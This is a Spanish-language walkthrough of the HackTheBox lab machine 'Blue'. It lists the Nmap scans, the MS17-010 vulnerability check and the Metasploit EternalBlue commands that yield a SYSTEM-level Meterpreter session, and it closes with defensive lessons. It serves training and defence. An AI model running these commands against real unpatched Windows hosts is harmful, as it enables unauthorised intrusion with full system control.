# Blue — HackTheBox

<img src="../../../img/writeups/hackthebox-facil-blue.svg" width="100%" alt="Blue">

**Dificultad:** Fácil | **SO:** Windows (Windows 7 Professional 7601 Service Pack 1, según `smb-os-discovery`: computer name `haris-PC`, workgroup `WORKGROUP`) | **Fecha:** 27/12/2026 | **Autor:** krinoxx | **Plataforma:** [Blue (HackTheBox)](https://app.hackthebox.com/machines/Blue)

Máquina fácil y clásica de HackTheBox que no expone ningún servicio web: toda la superficie de ataque visible está en los puertos de red de Windows (RPC, NetBIOS, SMB). El vector de entrada es **MS17-010 / EternalBlue** (**CVE-2017-0143**), una vulnerabilidad crítica de ejecución remota de código en servidores SMBv1 de Windows, explotable de forma no autenticada con el módulo de Metasploit `exploit/windows/smb/ms17_010_eternalblue`. Al tratarse de una vulnerabilidad del propio kernel/driver SMB, la explotación entrega directamente una sesión de Meterpreter con privilegios de `NT AUTHORITY\SYSTEM`, sin necesidad de ninguna fase adicional de escalada de privilegios.

## Índice
- [Reconocimiento](#reconocimiento)
- [Enumeración de servicios](#enumeración-de-servicios)
- [Acceso inicial](#acceso-inicial)
- [Escalada de privilegios](#escalada-de-privilegios)
- [Lecciones aprendidas](#lecciones-aprendidas)
  - [Desde el punto de vista del atacante](#desde-el-punto-de-vista-del-atacante)
  - [Desde el punto de vista del defensor](#desde-el-punto-de-vista-del-defensor)

---

## Reconocimiento

Se lanza un escaneo rápido de todos los puertos TCP con Nmap, con descubrimiento de host desactivado (`-Pn`), sin resolución de DNS y a ritmo alto (`--min-rate 5000`), guardando la salida en formato "grepable" (`-oG allPorts`).

#### Captura 01 — nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn contra todos los puertos TCP

<img src="capturas/01-nmap-allports.png" width="100%">

```
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.129.8.18 -oG allPorts
```

Aparecen abiertos los puertos 135 (msrpc), 139 (netbios-ssn), 445 (microsoft-ds) y un rango de puertos altos (49152-49157), típicos de RPC dinámico en Windows. Como complemento se usa un pequeño script (`whichSystem.py`) que estima el sistema operativo a partir del TTL de la respuesta ICMP/TCP.

#### Captura 02 — whichSystem.py 10.129.8.18 estimando el SO por el TTL

<img src="capturas/02-whichsystem.png" width="100%">

```
whichSystem.py 10.129.8.18
```

El TTL recibido (127) apunta a un sistema Windows, lo que encaja con el conjunto de puertos abiertos (nada de FTP/SSH típicos de Linux). Con la lista de puertos ya localizada se lanza un escaneo de versiones y scripts por defecto (`-sCV`) dirigido solo a esos puertos.

#### Captura 03 — nmap -sCV dirigido a los puertos 135, 139, 445 y el rango 49152-49157

<img src="capturas/03-nmap-scv.png" width="100%">

```
nmap -sCV -p135,139,445,49152,49153,49154,49155,49156,49157 10.129.8.18 -oN targeted
```

El resultado confirma **Windows 7 Professional 7601 Service Pack 1** (workgroup `WORKGROUP`, nombre de equipo `haris-PC`) y añade dos detalles clave: la firma de mensajes SMB está deshabilitada (`smb-security-mode: message_signing: disabled (dangerous, but default)`) y el script `smb2-security-mode` indica "Message signing enabled but not required". Son indicios de una configuración SMB poco endurecida, típica de versiones antiguas de Windows.

## Enumeración de servicios

No hay servicio web ni otros puertos que enumerar en esta máquina, así que el siguiente paso lógico es comprobar si esta versión de Windows 7 es vulnerable a la conocida familia de fallos SMBv1 posteriores a WannaCry, usando el script `smb-vuln-ms17-010` de Nmap.

#### Captura 04 — nmap --script smb-vuln-ms17-010 -p445 confirmando la vulnerabilidad

<img src="capturas/04-nmap-ms17-010.png" width="100%">

```
nmap --script smb-vuln-ms17-010 -p445 10.129.8.18
```

Nmap confirma que el objetivo es **VULNERABLE** a **MS17-010 (CVE-2017-0143)**, una vulnerabilidad crítica de ejecución remota de código en servidores SMBv1 de Microsoft. Con esta confirmación se busca en Metasploit los módulos disponibles para explotarla.

#### Captura 05 — msfconsole -q buscando "eternalblue"

<img src="capturas/05-msf-search.png" width="100%">

```
search eternalblue
```

Aparecen varios módulos relacionados: `exploit/windows/smb/ms17_010_eternalblue` (el exploit "clásico" de EternalBlue), `exploit/windows/smb/ms17_010_psexec` (variante que entrega la carga via PsExec sobre el pipe SMB) y módulos auxiliares de detección y ejecución de comandos.

## Acceso inicial

Se carga el módulo `ms17_010_eternalblue` y se configuran el objetivo y el listener.

#### Captura 06 — exploit/windows/smb/ms17_010_eternalblue configurado y lanzado por primera vez

<img src="capturas/06-eternalblue-run.png" width="100%">

```
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS 10.129.8.18
set LHOSTS 10.10.15.114
run
```

En este primer intento se comete un error tipográfico: `LHOSTS` en lugar de `LHOST`. Metasploit avisa de que no reconoce la opción (`[!] Unknown datastore option: LHOSTS. Did you mean LHOST?`) pero la acepta igualmente como variable genérica, dejando la opción real `LHOST` en su valor por defecto (la IP de la interfaz local de VirtualBox, `192.168.1.172`, en vez de la IP de la VPN de HTB). El resultado es que el handler reverso escucha en una interfaz a la que la máquina objetivo no puede llegar, y la cadena de exploits termina en fallos y timeouts (`RubySMB::Error::CommunicationError`, `Rex::ConnectionTimeout`).

Se prueba entonces la variante `ms17_010_psexec`, que depende de encontrar un "named pipe" SMB accesible para entregar la carga.

#### Captura 07 — exploit/windows/smb/ms17_010_psexec configurado (con el mismo error LHOSTS) y el handler arrancando

<img src="capturas/07-psexec-run.png" width="100%">

```
use exploit/windows/smb/ms17_010_psexec
set RHOSTS 10.129.8.18
set LHOSTS 10.10.15.114
run
```

#### Captura 08 — Resultado del intento: "Unable to find accessible named pipe!"

<img src="capturas/08-psexec-fail.png" width="100%">

El fallo persiste porque el problema de fondo no es el pipe, sino que el handler sigue escuchando en la interfaz incorrecta. Antes de seguir, se revisan las opciones del módulo para descartar otras causas.

#### Captura 09 — show options del módulo psexec: RHOSTS, SHARE (ADMIN$), NAMED_PIPES y el payload con LHOST en 192.168.1.172

<img src="capturas/09-show-options.png" width="100%">

Al detectar que `LHOST` sigue apuntando a la IP local de VirtualBox en vez de a la IP del túnel VPN de HTB (`10.10.15.114`), se vuelve al exploit `ms17_010_eternalblue` y esta vez se fija la opción correcta, sin la "S" de más.

#### Captura 10 — exploit/windows/smb/ms17_010_eternalblue con LHOST (sin "S") configurado correctamente y ejecución exitosa

<img src="capturas/10-eternalblue-exito.png" width="100%">

```
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS 10.129.8.18
set LHOST 10.10.15.114
run
```

Esta vez el handler arranca en la IP correcta (`10.10.15.114:4444`) y el exploit completa toda la cadena: comprobación de vulnerabilidad, "groom" de la memoria no paginada, envío de los buffers SMBv2, overwrite de EternalBlue y, finalmente, el envío del "egg". Se abre una **sesión de Meterpreter** contra `10.129.8.18`.

## Escalada de privilegios

No hace falta ninguna técnica adicional de escalada: el exploit de EternalBlue corrompe memoria del propio kernel/driver SMB, por lo que la sesión obtenida ya corre con privilegios de `NT AUTHORITY\SYSTEM`. Desde una shell, se accede directamente al escritorio del administrador para capturar la flag de root/system.

#### Captura 11 — dir y type root.txt en el escritorio del Administrador

<img src="capturas/11-root-flag.png" width="100%">

```
dir
type root.txt
```

Y, por completitud, también se recupera la flag de usuario desde el perfil `haris`.

#### Captura 12 — cd Desktop y type user.txt en el perfil del usuario haris

<img src="capturas/12-user-flag.png" width="100%">

```
cd Desktop
type user.txt
```

## Lecciones aprendidas

### Desde el punto de vista del atacante

- Un escaneo de puertos seguido de un `-sCV` dirigido es suficiente para detectar de forma pasiva (sin exploit) si una máquina Windows es vulnerable a MS17-010: basta con lanzar el script `smb-vuln-ms17-010` de Nmap antes de intentar nada más invasivo.
- Un simple error tipográfico en Metasploit (`LHOSTS` en vez de `LHOST`) no siempre produce un error claro: la consola puede aceptar la opción mal escrita como variable genérica y dejar la opción real en su valor por defecto, dando lugar a fallos de conexión difíciles de diagnosticar si no se revisan las `show options` con calma.
- Cuando un exploit SMB falla con errores de timeout o "no se encuentra un named pipe accesible", conviene primero descartar problemas de red/listener (IP de `LHOST` incorrecta, interfaz equivocada) antes de asumir que el objetivo no es vulnerable.
- Al ser una vulnerabilidad de kernel, EternalBlue entrega la sesión con privilegios de `SYSTEM` directamente: no hace falta buscar ninguna vía adicional de escalada de privilegios en esta máquina.

### Desde el punto de vista del defensor

- Aplicar los parches de MS17-010 (marzo de 2017) o, si el sistema es demasiado antiguo para recibir soporte, deshabilitar SMBv1 por completo, elimina este vector de ataque de raíz.
- Habilitar la firma de mensajes SMB como obligatoria (no solo "enabled but not required"), ya que Nmap detecta aquí que está deshabilitada por defecto y que el modo SMBv2 no la exige.
- Restringir el acceso a los puertos 135, 139 y 445 desde redes no confiables mediante firewall, ya que estos servicios no deberían estar expuestos directamente a Internet.
- Mantener sistemas operativos fuera de soporte (como Windows 7) fuera de redes de producción, o aislados y con mitigaciones compensatorias, dado que ya no reciben parches de seguridad de forma rutinaria.

---

*Writeup educativo en entorno controlado.*
